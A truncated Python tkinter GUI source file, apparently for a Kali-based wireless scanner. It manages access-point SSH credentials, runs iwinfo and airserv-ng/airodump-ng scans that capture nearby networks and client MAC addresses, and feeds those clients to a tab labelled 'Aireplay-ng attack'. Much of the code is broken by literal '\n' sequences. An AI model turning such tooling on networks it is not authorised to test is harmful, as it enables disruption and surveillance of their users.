import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext, filedialog
import threading
import time
import csv
import os
import re # Added for regex in ESSID check

# Import managers from previous files
from db_manager import DBManager
from ap_manager import APManager
# from ssh_manager import SSHManager # APManager uses it internally, no direct import needed here

class APScannerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Kali SSH AP Scanner")
        self.root.geometry("1200x800") # Increased window size
        self.root.option_add('*tearOff', False) # Disable tear-off for menus

        self.db_manager = DBManager()
        self.ap_manager = APManager(self.db_manager)

        self._create_notebook()
        self._create_add_ap_tab()
        self._create_iwinfo_scan_tab()
        self._create_airserv_scan_tab()
        self._create_aireplay_attack_tab() # New tab

        self._load_access_points() # Load APs when app starts

        # Ensure cleanup on app close
        self.root.protocol("WM_DELETE_WINDOW", self._on_closing)

        # Variables to hold current scan/attack state
        self.current_airserv_ap_id = None
        self.current_airserv_frequency = None
        self.current_airserv_remote_ip = None
        self.current_airserv_port = None
        self.current_airserv_radio_interface = None
        self.current_airserv_channel = None

        self.airodump_live_data = {} # To store the latest airodump-ng parsed data for aireplay tab

    def _create_notebook(self):
        self.notebook = ttk.Notebook(self.root)
        self.notebook.pack(expand=True, fill="both", padx=10, pady=10)

        self.add_ap_frame = ttk.Frame(self.notebook)
        self.iwinfo_scan_frame = ttk.Frame(self.notebook)
        self.airserv_scan_frame = ttk.Frame(self.notebook)
        self.aireplay_attack_frame = ttk.Frame(self.notebook) # New frame for aireplay tab

        self.add_ap_frame.pack(fill="both", expand=True)
        self.iwinfo_scan_frame.pack(fill="both", expand=True)
        self.airserv_scan_frame.pack(fill="both", expand=True)
        self.aireplay_attack_frame.pack(fill="both", expand=True)

        self.notebook.add(self.add_ap_frame, text="1. إضافة/إدارة نقاط الوصول")
        self.notebook.add(self.iwinfo_scan_frame, text="2. مسح iwinfo")
        self.notebook.add(self.airserv_scan_frame, text="3. مسح Airserv-ng/Airodump-ng")
        self.notebook.add(self.aireplay_attack_frame, text="4. هجوم Aireplay-ng") # Add new tab

    # --- Tab 1: Add/Manage Access Points ---
    def _create_add_ap_tab(self):
        # Input fields for AP details
        input_frame = ttk.LabelFrame(self.add_ap_frame, text="بيانات نقطة الوصول الجديدة")
        input_frame.pack(padx=10, pady=10, fill="x")

        labels = [\"اسم الاكسس:\", \"عنوان IP:\", \"اسم المستخدم:\", \"كلمة المرور:\", \"المجموعة (اختياري):\"]\
        self.ap_entries = {}\n        for i, label_text in enumerate(labels):\n            ttk.Label(input_frame, text=label_text).grid(row=i, column=0, padx=5, pady=2, sticky="w")\n            entry = ttk.Entry(input_frame, width=40)\n            entry.grid(row=i, column=1, padx=5, pady=2, sticky="ew")\n            self.ap_entries[label_text.replace(":", "").strip()] = entry\n            if "كلمة المرور" in label_text:\n                entry.config(show="*")\n\n        # Buttons\n        button_frame = ttk.Frame(self.add_ap_frame)\n        button_frame.pack(pady=5)\n        ttk.Button(button_frame, text="إضافة نقطة وصول", command=self._add_access_point).pack(side="left", padx=5)\n        ttk.Button(button_frame, text="تحديث نقطة وصول", command=self._update_access_point).pack(side="left", padx=5)\n        ttk.Button(button_frame, text="حذف نقطة وصول", command=self._delete_access_point).pack(side="left", padx=5)\n        ttk.Button(button_frame, text="مسح الحقول", command=self._clear_ap_entries).pack(side="left", padx=5)\n\n        # List of existing APs\n        ap_list_frame = ttk.LabelFrame(self.add_ap_frame, text="نقاط الوصول المضافة")\n        ap_list_frame.pack(padx=10, pady=10, fill="both", expand=True)\n\n        self.ap_tree = ttk.Treeview(ap_list_frame, columns=("ID", "Name", "IP", "User", "Group"), show="headings")\n        self.ap_tree.heading("ID", text="ID")\n        self.ap_tree.heading("Name", text="الاسم")\n        self.ap_tree.heading("IP", text="IP")\n        self.ap_tree.heading("User", text="المستخدم")\n        self.ap_tree.heading("Group", text="المجموعة")\n\n        self.ap_tree.column("ID", width=50, stretch=tk.NO)\n        self.ap_tree.column("Name", width=150)\n        self.ap_tree.column("IP", width=120)\n        self.ap_tree.column("User", width=100)\n        self.ap_tree.column("Group", width=100)\n\n        self.ap_tree.pack(fill="both", expand=True)\n        self.ap_tree.bind("<<TreeviewSelect>>", self._on_ap_select)\n\n        # Scrollbar for the treeview\n        scrollbar = ttk.Scrollbar(ap_list_frame, orient="vertical", command=self.ap_tree.yview)\n        self.ap_tree.configure(yscrollcommand=scrollbar.set)\n        scrollbar.pack(side="right", fill="y")\n\n    def _load_access_points(self):\n        for item in self.ap_tree.get_children():\n            self.ap_tree.delete(item)\n        aps = self.db_manager.get_access_points()\n        for ap in aps:\n            self.ap_tree.insert("", "end", values=ap)\n\n        # Also update comboboxes in other tabs\n        self._populate_iwinfo_ap_combobox()\n        self._populate_airserv_ap_combobox()\n        self._populate_aireplay_ap_combobox()\n\n    def _add_access_point(self):\n        name = self.ap_entries["اسم الاكسس"].get()\n        ip = self.ap_entries["عنوان IP"].get()\n        username = self.ap_entries["اسم المستخدم"].get()\n        password = self.ap_entries["كلمة المرور"].get()\n        group = self.ap_entries["المجموعة (اختياري)"].get() or None\n\n        if not all([name, ip, username, password]):\n            messagebox.showerror("خطأ", "الرجاء إدخال جميع الحقول المطلوبة (الاسم، IP، اسم المستخدم، كلمة المرور).")\n            return\n\n        if self.db_manager.add_access_point(name, ip, username, password, group):\n            messagebox.showinfo("نجاح", f"تم إضافة نقطة الوصول {name} بنجاح.")\n            self._load_access_points()\n            self._clear_ap_entries()\n        else:\n            messagebox.showerror("خطأ", f"فشل إضافة نقطة الوصول {name}. قد يكون الاسم أو IP موجودًا بالفعل.")\n\n    def _update_access_point(self):\n        selected_item = self.ap_tree.focus()\n        if not selected_item:\n            messagebox.showerror("خطأ", "الرجاء تحديد نقطة وصول لتحديثها.")\n            return\n\n        ap_id = self.ap_tree.item(selected_item, "values")[0]\n        name = self.ap_entries["اسم الاكسس"].get()\n        ip = self.ap_entries["عنوان IP"].get()\n        username = self.ap_entries["اسم المستخدم"].get()\n        password = self.ap_entries["كلمة المرور"].get()\n        group = self.ap_entries["المجموعة (اختياري)"].get() or None\n\n        if not all([name, ip, username, password]):\n            messagebox.showerror("خطأ", "الرجاء إدخال جميع الحقول المطلوبة (الاسم، IP، اسم المستخدم، كلمة المرور).")\n            return\n\n        if self.db_manager.update_access_point(ap_id, name, ip, username, password, group):\n            messagebox.showinfo("نجاح", f"تم تحديث نقطة الوصول {name} بنجاح.")\n            self._load_access_points()\n            self._clear_ap_entries()\n        else:\n            messagebox.showerror("خطأ", f"فشل تحديث نقطة الوصول {name}.")\n\n    def _delete_access_point(self):\n        selected_item = self.ap_tree.focus()\n        if not selected_item:\n            messagebox.showerror("خطأ", "الرجاء تحديد نقطة وصول لحذفها.")\n            return\n\n        ap_id = self.ap_tree.item(selected_item, "values")[0]\n        ap_name = self.ap_tree.item(selected_item, "values")[1]\n\n        if messagebox.askyesno("تأكيد الحذف", f"هل أنت متأكد من حذف نقطة الوصول {ap_name}؟ سيتم حذف جميع نتائج المسح المرتبطة بها."):\n            if self.db_manager.delete_access_point(ap_id):\n                messagebox.showinfo("نجاح", f"تم حذف نقطة الوصول {ap_name} بنجاح.")\n                self._load_access_points()\n                self._clear_ap_entries()\n            else:\n                messagebox.showerror("خطأ", f"فشل حذف نقطة الوصول {ap_name}.")\n\n    def _on_ap_select(self, event):\n        selected_item = self.ap_tree.focus()\n        if selected_item:\n            values = self.ap_tree.item(selected_item, "values")\n            ap_data = self.db_manager.get_access_point_by_id(values[0]) # Fetch full data including password\n            if ap_data:\n                self.ap_entries["اسم الاكسس"].delete(0, tk.END)\n                self.ap_entries["اسم الاكسس"].insert(0, ap_data[1])\n                self.ap_entries["عنوان IP"].delete(0, tk.END)\n                self.ap_entries["عنوان IP"].insert(0, ap_data[2])\n                self.ap_entries["اسم المستخدم"].delete(0, tk.END)\n                self.ap_entries["اسم المستخدم"].insert(0, ap_data[3])\n                self.ap_entries["كلمة المرور"].delete(0, tk.END)\n                self.ap_entries["كلمة المرور"].insert(0, ap_data[4]) # Display password for editing (be cautious in real app)\n                self.ap_entries["المجموعة (اختياري)"].delete(0, tk.END)\n                self.ap_entries["المجموعة (اختياري)"].insert(0, ap_data[5] if ap_data[5] else "")\n\n    def _clear_ap_entries(self):\n        for entry in self.ap_entries.values():\n            entry.delete(0, tk.END)\n\n    # --- Tab 2: iwinfo Scan ---\n    def _create_iwinfo_scan_tab(self):\n        control_frame = ttk.LabelFrame(self.iwinfo_scan_frame, text="خيارات مسح iwinfo")\n        control_frame.pack(padx=10, pady=10, fill="x")\n\n        ttk.Label(control_frame, text="اختر نقطة وصول:").grid(row=0, column=0, padx=5, pady=2, sticky="w")\n        self.iwinfo_ap_combobox = ttk.Combobox(control_frame, state="readonly", width=30)\n        self.iwinfo_ap_combobox.grid(row=0, column=1, padx=5, pady=2, sticky="ew")\n        self.iwinfo_ap_combobox.bind("<<ComboboxSelected>>", self._on_iwinfo_ap_select)\n\n        ttk.Label(control_frame, text="اختر التردد:").grid(row=1, column=0, padx=5, pady=2, sticky="w")\n        self.iwinfo_freq_combobox = ttk.Combobox(control_frame, state="readonly", width=30)\n        self.iwinfo_freq_combobox.grid(row=1, column=1, padx=5, pady=2, sticky="ew")\n\n        self.iwinfo_start_button = ttk.Button(control_frame, text="بدء المسح", command=self._start_iwinfo_scan)\n        self.iwinfo_start_button.grid(row=0, column=2, padx=10, pady=2)\n        self.iwinfo_stop_button = ttk.Button(control_frame, text="إيقاف المسح", command=self._stop_iwinfo_scan, state="disabled")\n        self.iwinfo_stop_button.grid(row=1, column=2, padx=10, pady=2)\n\n        ttk.Button(control_frame, text="تصدير النتائج (CSV)", command=self._export_iwinfo_results).grid(row=0, column=3, padx=10, pady=2)\n        ttk.Button(control_frame, text="عرض الأرشيف", command=self._show_iwinfo_archive).grid(row=1, column=3, padx=10, pady=2)\n\n        # Live results display\n        results_frame = ttk.LabelFrame(self.iwinfo_scan_frame, text="نتائج المسح الحية (iwinfo)")\n        results_frame.pack(padx=10, pady=10, fill="both", expand=True)\n\n        self.iwinfo_results_tree = ttk.Treeview(results_frame, columns=("Timestamp", "ESSID", "BSSID", "Channel", "Signal", "Noise", "Quality", "Bitrate", "Encryption"), show="headings")\n        self.iwinfo_results_tree.heading("Timestamp", text="الوقت")\n        self.iwinfo_results_tree.heading("ESSID", text="ESSID")\n        self.iwinfo_results_tree.heading("BSSID", text="BSSID")\n        self.iwinfo_results_tree.heading("Channel", text="القناة")\n        self.iwinfo_results_tree.heading("Signal", text="الإشارة (dBm)")\n        self.iwinfo_results_tree.heading("Noise", text="الضوضاء (dBm)")\n        self.iwinfo_results_tree.heading("Quality", text="الجودة (%)")\n        self.iwinfo_results_tree.heading("Bitrate", text="معدل البت")\n        self.iwinfo_results_tree.heading("Encryption", text="التشفير")\n\n        self.iwinfo_results_tree.column("Timestamp", width=120, stretch=tk.NO)\n        self.iwinfo_results_tree.column("ESSID", width=150)\n        self.iwinfo_results_tree.column("BSSID", width=120)\n        self.iwinfo_results_tree.column("Channel", width=60, stretch=tk.NO)\n        self.iwinfo_results_tree.column("Signal", width=80, stretch=tk.NO)\n        self.iwinfo_results_tree.column("Noise", width=80, stretch=tk.NO)\n        self.iwinfo_results_tree.column("Quality", width=80, stretch=tk.NO)\n        self.iwinfo_results_tree.column("Bitrate", width=100)\n        self.iwinfo_results_tree.column("Encryption", width=100)\n\n        self.iwinfo_results_tree.pack(fill="both", expand=True)\n        scrollbar_iwinfo = ttk.Scrollbar(results_frame, orient="vertical", command=self.iwinfo_results_tree.yview)\n        self.iwinfo_results_tree.configure(yscrollcommand=scrollbar_iwinfo.set)\n        scrollbar_iwinfo.pack(side="right", fill="y")\n\n        self._populate_iwinfo_ap_combobox()\n\n    def _populate_iwinfo_ap_combobox(self):\n        aps = self.db_manager.get_access_points()\n        self.iwinfo_ap_map = {f"{ap[1]} ({ap[2]})": ap[0] for ap in aps} # {Name (IP): ID}\n        self.iwinfo_ap_combobox["values"] = list(self.iwinfo_ap_map.keys())\n        if aps:\n            self.iwinfo_ap_combobox.set(list(self.iwinfo_ap_map.keys())[0])\n            self._on_iwinfo_ap_select() # Trigger selection to load frequencies\n\n    def _on_iwinfo_ap_select(self, event=None):\n        selected_ap_text = self.iwinfo_ap_combobox.get()\n        if not selected_ap_text:\n            self.iwinfo_freq_combobox["values"] = []\n            self.iwinfo_freq_combobox.set("")\n            return\n\n        ap_id = self.iwinfo_ap_map[selected_ap_text]\n        radios = self.ap_manager.get_ap_radios(ap_id)\n        self.iwinfo_radio_map = radios # {2.4GHz: wlan0, 5GHz: wlan1}\n        self.iwinfo_freq_combobox["values"] = list(radios.keys())\n        if radios:\n            self.iwinfo_freq_combobox.set(list(radios.keys())[0])\n        else:\n            self.iwinfo_freq_combobox.set("")\n            messagebox.showwarning("تحذير", "لم يتم العثور على واجهات راديو على نقطة الوصول المحددة.")\n\n    def _start_iwinfo_scan(self):\n        selected_ap_text = self.iwinfo_ap_combobox.get()\n        selected_freq = self.iwinfo_freq_combobox.get()\n\n        if not selected_ap_text or not selected_freq:\n            messagebox.showerror("خطأ", "الرجاء اختيار نقطة وصول وتردد.")\n            return\n\n        ap_id = self.iwinfo_ap_map[selected_ap_text]\n        radio_interface = self.iwinfo_radio_map.get(selected_freq)\n\n        if not radio_interface:\n            messagebox.showerror("خطأ", "واجهة الراديو غير متوفرة للتردد المختار.")\n            return\n\n        self.iwinfo_start_button.config(state="disabled")\n        self.iwinfo_stop_button.config(state="normal")\n        self.iwinfo_results_tree.delete(*self.iwinfo_results_tree.get_children()) # Clear previous results\n\n        def callback(status, data):\n            if status == "Success":\n                self.root.after(0, lambda: self._update_iwinfo_display(data))\n                # Reschedule after a delay, only if stop button is still active\n                if self.iwinfo_stop_button['state'] == 'normal':\n                    self.root.after(5000, lambda: self._start_iwinfo_scan_periodic(ap_id, selected_freq, radio_interface))\n            elif status == "Error":\n                self.root.after(0, lambda: messagebox.showerror("خطأ في المسح", data))\n                self.root.after(0, self._reset_iwinfo_buttons)\n            elif status == "Info":\n                self.root.after(0, lambda: messagebox.showinfo("معلومات المسح", data))\n                self.root.after(0, self._reset_iwinfo_buttons)\n\n        # Start initial scan\n        self.ap_manager.start_iwinfo_scan(ap_id, selected_freq, radio_interface, callback)\n\n    def _start_iwinfo_scan_periodic(self, ap_id, frequency, radio_interface):\n        # This function is called periodically to refresh the scan\n        if self.iwinfo_stop_button['state'] == 'normal': # Only continue if scan is active\n            def callback(status, data):\n                if status == "Success":\n                    self.root.after(0, lambda: self._update_iwinfo_display(data))\n                    if self.iwinfo_stop_button['state'] == 'normal':\n                        self.root.after(5000, lambda: self._start_iwinfo_scan_periodic(ap_id, frequency, radio_interface))\n                elif status == "Error":\n                    self.root.after(0, lambda: messagebox.showerror("خطأ في المسح", data))\n                    self.root.after(0, self._reset_iwinfo_buttons)\n                elif status == "Info":\n                    self.root.after(0, lambda: messagebox.showinfo("معلومات المسح", data))\n                    self.root.after(0, self._reset_iwinfo_buttons)\n\n            self.ap_manager.start_iwinfo_scan(ap_id, frequency, radio_interface, callback)\n\n    def _stop_iwinfo_scan(self):\n        # This just stops the periodic rescheduling. The current scan will finish.\n        self._reset_iwinfo_buttons()\n        messagebox.showinfo("إيقاف المسح", "تم إيقاف تحديث مسح iwinfo الدوري.")\n\n    def _reset_iwinfo_buttons(self):\n        self.iwinfo_start_button.config(state="normal")\n        self.iwinfo_stop_button.config(state="disabled")\n\n    def _update_iwinfo_display(self, data):\n        self.iwinfo_results_tree.delete(*self.iwinfo_results_tree.get_children())\n        for net in data:\n            self.iwinfo_results_tree.insert("", "end", values=(\n                net[0], net[1], net[2], net[3], net[4], net[5], net[6], net[7], net[8]\n            ))\n\n    def _export_iwinfo_results(self):\n        selected_ap_text = self.iwinfo_ap_combobox.get()\n        selected_freq = self.iwinfo_freq_combobox.get()\n\n        if not selected_ap_text or not selected_freq:\n            messagebox.showerror("خطأ", "الرجاء اختيار نقطة وصول وتردد لتصدير النتائج.")\n            return\n\n        ap_id = self.iwinfo_ap_map[selected_ap_text]\n        filename = filedialog.asksaveasfilename(defaultextension=".csv",\n                                                initialfile=f"iwinfo_scan_results_{ap_id}_{selected_freq.replace('.', '')}_{int(time.time())}.csv",\n                                                filetypes=[("CSV files", "*.csv"), ("All files", "*.*")])\n        if filename:\n            if self.ap_manager.export_iwinfo_results_to_csv(ap_id, selected_freq, filename):\n                messagebox.showinfo("تصدير", f"تم تصدير نتائج iwinfo إلى {filename}")\n            else:\n                messagebox.showerror("خطأ", "فشل تصدير نتائج iwinfo.")\n\n    def _show_iwinfo_archive(self):\n        selected_ap_text = self.iwinfo_ap_combobox.get()\n        selected_freq = self.iwinfo_freq_combobox.get()\n\n        if not selected_ap_text or not selected_freq:\n            messagebox.showerror("خطأ", "الرجاء اختيار نقطة وصول وتردد لعرض الأرشيف.")\n            return\n\n        ap_id = self.iwinfo_ap_map[selected_ap_text]\n        archive_data = self.ap_manager.get_iwinfo_archive_for_display(ap_id, selected_freq)\n\n        if not archive_data:\n            messagebox.showinfo("الأرشيف", "لا يوجد أرشيف متاح لهذا التردد ونقطة الوصول.")\n            return\n\n        archive_window = tk.Toplevel(self.root)\n        archive_window.title(f"أرشيف iwinfo لـ {selected_ap_text} - {selected_freq}")\n        archive_window.geometry("900x500")\n\n        archive_tree = ttk.Treeview(archive_window, columns=("Timestamp", "ESSID", "BSSID", "Channel", "Signal", "Noise", "Quality", "Bitrate", "Encryption", "Change Type"), show="headings")\n        archive_tree.heading("Timestamp", text="الوقت")\n        archive_tree.heading("ESSID", text="ESSID")\n        archive_tree.heading("BSSID", text="BSSID")\n        archive_tree.heading("Channel", text="القناة")\n        archive_tree.heading("Signal", text="الإشارة (dBm)")\n        archive_tree.heading("Noise", text="الضوضاء (dBm)")\n        archive_tree.heading("Quality", text="الجودة (%)")\n        archive_tree.heading("Bitrate", text="معدل البت")\n        archive_tree.heading("Encryption", text="التشفير")\n        archive_tree.heading("Change Type", text="نوع التغيير")\n\n        archive_tree.column("Timestamp", width=120, stretch=tk.NO)\n        archive_tree.column("ESSID", width=120)\n        archive_tree.column("BSSID", width=100)\n        archive_tree.column("Channel", width=50, stretch=tk.NO)\n        archive_tree.column("Signal", width=70, stretch=tk.NO)\n        archive_tree.column("Noise", width=70, stretch=tk.NO)\n        archive_tree.column("Quality", width=70, stretch=tk.NO)\n        archive_tree.column("Bitrate", width=80)\n        archive_tree.column("Encryption", width=80)\n        archive_tree.column("Change Type", width=80)\n\n        for entry in archive_data:\n            archive_tree.insert("", "end", values=(\n                entry[0], entry[1], entry[2], entry[3], entry[4],\n                entry[5], entry[6], entry[7], entry[8], entry[9]\n            ))\n        archive_tree.pack(fill="both", expand=True, padx=10, pady=10)\n\n        scrollbar_archive = ttk.Scrollbar(archive_window, orient="vertical", command=archive_tree.yview)\n        archive_tree.configure(yscrollcommand=scrollbar_archive.set)\n        scrollbar_archive.pack(side="right", fill="y")\n\n\n    # --- Tab 3: Airserv-ng / Airodump-ng Scan ---\n    def _create_airserv_scan_tab(self):\n        control_frame = ttk.LabelFrame(self.airserv_scan_frame, text="خيارات مسح Airserv-ng/Airodump-ng")\n        control_frame.pack(padx=10, pady=10, fill="x")\n\n        ttk.Label(control_frame, text="اختر نقطة وصول:").grid(row=0, column=0, padx=5, pady=2, sticky="w")\n        self.airserv_ap_combobox = ttk.Combobox(control_frame, state="readonly", width=30)\n        self.airserv_ap_combobox.grid(row=0, column=1, padx=5, pady=2, sticky="ew")\n        self.airserv_ap_combobox.bind("<<ComboboxSelected>>", self._on_airserv_ap_select)\n\n        ttk.Label(control_frame, text="اختر التردد:").grid(row=1, column=0, padx=5, pady=2, sticky="w")\n        self.airserv_freq_combobox = ttk.Combobox(control_frame, state="readonly", width=30)\n        self.airserv_freq_combobox.grid(row=1, column=1, padx=5, pady=2, sticky="ew")\n\n        ttk.Label(control_frame, text="القناة (مثال: 1 لـ 2.4GHz):").grid(row=2, column=0, padx=5, pady=2, sticky="w")\n        self.airserv_channel_entry = ttk.Entry(control_frame, width=30)\n        self.airserv_channel_entry.grid(row=2, column=1, padx=5, pady=2, sticky="ew")\n\n        ttk.Label(control_frame, text="منفذ Airserv-ng (مثال: 666 لـ 2.4GHz, 777 لـ 5GHz):").grid(row=3, column=0, padx=5, pady=2, sticky="w")\n        self.airserv_port_entry = ttk.Entry(control_frame, width=30)\n        self.airserv_port_entry.grid(row=3, column=1, padx=5, pady=2, sticky="ew")\n        self.airserv_port_entry.insert(0, "666") # Default port\n\n        self.airserv_start_button = ttk.Button(control_frame, text="بدء المسح", command=self._start_airserv_airodump_scan)\n        self.airserv_start_button.grid(row=0, column=2, padx=10, pady=2)\n        self.airserv_stop_button = ttk.Button(control_frame, text="إيقاف المسح", command=self._stop_airserv_airodump_scan, state="disabled")\n        self.airserv_stop_button.grid(row=1, column=2, padx=10, pady=2)\n\n        ttk.Button(control_frame, text="تصدير النتائج (CSV)", command=self._export_airodump_results).grid(row=2, column=2, padx=10, pady=2)\n\n        # Live results display\n        results_frame = ttk.LabelFrame(self.airserv_scan_frame, text="نتائج المسح الحية (Airodump-ng)")\n        results_frame.pack(padx=10, pady=10, fill="both", expand=True)\n\n        self.airodump_results_text = scrolledtext.ScrolledText(results_frame, wrap=tk.WORD, width=80, height=20)\n        self.airodump_results_text.pack(fill="both", expand=True)\n        self.airodump_results_text.config(state="disabled") # Make it read-only\n\n        self._populate_airserv_ap_combobox()\n\n    def _populate_airserv_ap_combobox(self):\n        aps = self.db_manager.get_access_points()\n        self.airserv_ap_map = {f"{ap[1]} ({ap[2]})": ap[0] for ap in aps} # {Name (IP): ID}\n        self.airserv_ap_combobox["values"] = list(self.airserv_ap_map.keys())\n        if aps:\n            self.airserv_ap_combobox.set(list(self.airserv_ap_map.keys())[0])\n            self._on_airserv_ap_select() # Trigger selection to load frequencies\n\n    def _on_airserv_ap_select(self, event=None):\n        selected_ap_text = self.airserv_ap_combobox.get()\n        if not selected_ap_text:\n            self.airserv_freq_combobox["values"] = []\n            self.airserv_freq_combobox.set("")\n            return\n\n        ap_id = self.airserv_ap_map[selected_ap_text]\n        radios = self.ap_manager.get_ap_radios(ap_id)\n        self.airserv_radio_map = radios # {2.4GHz: wlan0, 5GHz: wlan1}\n        self.airserv_freq_combobox["values"] = list(radios.keys())\n        if radios:\n            self.airserv_freq_combobox.set(list(radios.keys())[0])\n            # Set default port based on frequency\n            if "2.4GHz" in radios and list(radios.keys())[0] == "2.4GHz":\n                self.airserv_port_entry.delete(0, tk.END)\n                self.airserv_port_entry.insert(0, "666")\n            elif "5GHz" in radios and list(radios.keys())[0] == "5GHz":\n                self.airserv_port_entry.delete(0, tk.END)\n                self.airserv_port_entry.insert(0, "777")\n        else:\n            self.airserv_freq_combobox.set("")\n            messagebox.showwarning("تحذير", "لم يتم العثور على واجهات راديو على نقطة الوصول المحددة.")\n\n    def _start_airserv_airodump_scan(self):\n        selected_ap_text = self.airserv_ap_combobox.get()\n        selected_freq = self.airserv_freq_combobox.get()\n        channel = self.airserv_channel_entry.get()\n        port = self.airserv_port_entry.get()\n\n        if not all([selected_ap_text, selected_freq, channel, port]):\n            messagebox.showerror("خطأ", "الرجاء إدخال جميع الحقول المطلوبة (نقطة الوصول، التردد، القناة، المنفذ).")\n            return\n        try:\n            channel = int(channel)\n            port = int(port)\n        except ValueError:\n            messagebox.showerror("خطأ", "القناة والمنفذ يجب أن يكونا أرقامًا صحيحة.")\n            return\n\n        ap_id = self.airserv_ap_map[selected_ap_text]\n        radio_interface = self.airserv_radio_map.get(selected_freq)\n        if not radio_interface:\n            messagebox.showerror("خطأ", "واجهة الراديو غير متوفرة للتردد المختار.")\n            return\n\n        ap_data = self.db_manager.get_access_point_by_id(ap_id)\n        remote_ip = ap_data[2]\n\n        # Store current scan parameters for potential use in aireplay tab\n        self.current_airserv_ap_id = ap_id\n        self.current_airserv_frequency = selected_freq\n        self.current_airserv_remote_ip = remote_ip\n        self.current_airserv_port = port\n        self.current_airserv_radio_interface = radio_interface\n        self.current_airserv_channel = channel\n\n        self.airserv_start_button.config(state="disabled")\n        self.airserv_stop_button.config(state="normal")\n        self.airodump_results_text.config(state="normal")\n        self.airodump_results_text.delete(1.0, tk.END)\n        self.airodump_results_text.insert(tk.END, "بدء تشغيل Airserv-ng على نقطة الوصول...\\n")\n        self.airodump_results_text.config(state="disabled")\n\n        # Callback for airserv-ng\n        def airserv_callback(status, data):\n            self.root.after(0, lambda: self._update_airserv_status(status, data, ap_id, selected_freq, remote_ip, port))\n\n        # Start airserv-ng on the remote AP\n        self.ap_manager.start_airserv_ng(ap_id, selected_freq, radio_interface, channel, port, airserv_callback)\n\n    def _update_airserv_status(self, status, data, ap_id, selected_freq, remote_ip, port):\n        self.airodump_results_text.config(state="normal")\n        if status == "Success":\n            self.airodump_results_text.insert(tk.END, f"تم تشغيل Airserv-ng بنجاح. PID: {data['pid']}, Interface: {data['monitor_interface']}, Port: {data['port']}\\n")\n            self.airodump_results_text.insert(tk.END, "بدء تشغيل Airodump-ng محليًا...\\n")\n            self.airodump_results_text.config(state="disabled")\n\n            # Callback for airodump-ng\n            def airodump_callback(airodump_status, airodump_data):\n                self.root.after(0, lambda: self._update_airodump_display(airodump_status, airodump_data, ap_id, selected_freq))\n\n            # Start airodump-ng locally\n            self.ap_manager.start_airodump_ng_scan(ap_id, selected_freq, remote_ip, port, airodump_callback)\n        elif status == "Error":\n            self.airodump_results_text.insert(tk.END, f"خطأ في تشغيل Airserv-ng: {data}\\n")\n            self.airodump_results_text.config(state="disabled")\n            self._reset_airserv_buttons()\n            messagebox.showerror("خطأ", f"فشل تشغيل Airserv-ng: {data}")\n        elif status == "Info":\n            self.airodump_results_text.insert(tk.END, f"معلومات Airserv-ng: {data}\\n")\n            self.airodump_results_text.config(state="disabled")\n            # If airserv-ng was already running, proceed to start airodump-ng\n            if "already running" in data:\n                def airodump_callback(airodump_status, airodump_data):\n                    self.root.after(0, lambda: self._update_airodump_display(airodump_status, airodump_data, ap_id, selected_freq))\n                self.ap_manager.start_airodump_ng_scan(ap_id, selected_freq, remote_ip, port, airodump_callback)\n\n    def _update_airodump_display(self, status, data, ap_id, frequency):\n        self.airodump_results_text.config(state="normal")\n        if status == "LiveUpdate":\n            self.airodump_live_data = data # Store for aireplay tab\n            self.airodump_results_text.delete(1.0, tk.END) # Clear previous live data\n            formatted_output = []\n            for (ap_ssid, ap_bssid, ap_channel), clients in data.items():\n                formatted_output.append(f"الشبكة: {ap_ssid} ({ap_bssid}) - القناة: {ap_channel} - العملاء: {len(clients)}")\n                for client in clients:\n                    formatted_output.append(f"  - ماك العميل: {client['Station MAC']} - الإشارة: {client['Signal']} dBm")\n            self.airodump_results_text.insert(tk.END, "\\n".join(formatted_output) + "\\n")\n            self.airodump_results_text.see(tk.END) # Scroll to bottom\n            self._update_aireplay_clients_list() # Update clients in aireplay tab\n        elif status == "Error":\n            self.airodump_results_text.insert(tk.END, f"خطأ في Airodump-ng: {data}\\n")\n            self.airodump_results_text.see(tk.END)\n            self._reset_airserv_buttons()\n            messagebox.showerror("خطأ", f"فشل Airodump-ng: {data}")\n        elif status == "Finished":\n            self.airodump_results_text.insert(tk.END, "تم إنهاء مسح Airodump-ng.\\n")\n            self.airodump_results_text.see(tk.END)\n            self._reset_airserv_buttons()\n        self.airodump_results_text.config(state="disabled")\n\n    def _stop_airserv_airodump_scan(self):\n        selected_ap_text = self.airserv_ap_combobox.get()\n        selected_freq = self.airserv_freq_combobox.get()\n\n        if not selected_ap_text or not selected_freq:\n            messagebox.showerror("خطأ", "لا يوجد مسح نشط لإيقافه.")\n            return\n\n        ap_id = self.airserv_ap_map[selected_ap_text]\n\n        # Stop airodump-ng first (local process)\n        if self.ap_manager.stop_airodump_ng_scan(ap_id, selected_freq):\n            self.airodump_results_text.config(state="normal")\n            self.airodump_results_text.insert(tk.END, "تم إيقاف Airodump-ng محليًا.\\n")\n            self.airodump_results_text.config(state="disabled")\n        else:\n            self.airodump_results_text.config(state="normal")\n            self.airodump_results_text.insert(tk.END, "لم يتم العثور على عملية Airodump-ng نشطة لإيقافها.\\n")\n            self.airodump_results_text.config(state="disabled")\n\n        # Then stop airserv-ng (remote process)\n        if self.ap_manager.stop_airserv_ng(ap_id, selected_freq):\n            self.airodump_results_text.config(state="normal")\n            self.airodump_results_text.insert(tk.END, "تم إيقاف Airserv-ng على نقطة الوصول.\\n")\n            self.airodump_results_text.config(state="disabled")\n        else:\n            self.airodump_results_text.config(state="normal")\n            self.airodump_results_text.insert(tk.END, "لم يتم العثور على عملية Airserv-ng نشطة لإيقافها.\\n")\n            self.airodump_results_text.config(state="disabled")\n\n        self._reset_airserv_buttons()\n        messagebox.showinfo("إيقاف المسح", "تم إيقاف مسح Airserv-ng/Airodump-ng.")\n\n        # Clear stored scan parameters\n        self.current_airserv_ap_id = None\n        self.current_airserv_frequency = None\n        self.current_airserv_remote_ip = None\n        self.current_airserv_port = None\n        self.current_airserv_radio_interface = None\n        self.current_airserv_channel = None\n        self.airodump_live_data = {}\n        self._update_aireplay_clients_list() # Clear clients in aireplay tab\n\n    def _reset_airserv_buttons(self):\n        self.airserv_start_button.config(state="normal")\n        self.airserv_stop_button.config(state="disabled")\n\n    def _export_airodump_results(self):\n        selected_ap_text = self.airserv_ap_combobox.get()\n        selected_freq = self.airserv_freq_combobox.get()\n\n        if not selected_ap_text or not selected_freq:\n            messagebox.showerror("خطأ", "الرجاء اختيار نقطة وصول وتردد لتصدير النتائج.")\n            return\n\n        ap_id = self.airserv_ap_map[selected_ap_text]\n        filename = filedialog.asksaveasfilename(defaultextension=".csv",\n                                                initialfile=f"airodump_scan_results_{ap_id}_{selected_freq.replace('.', 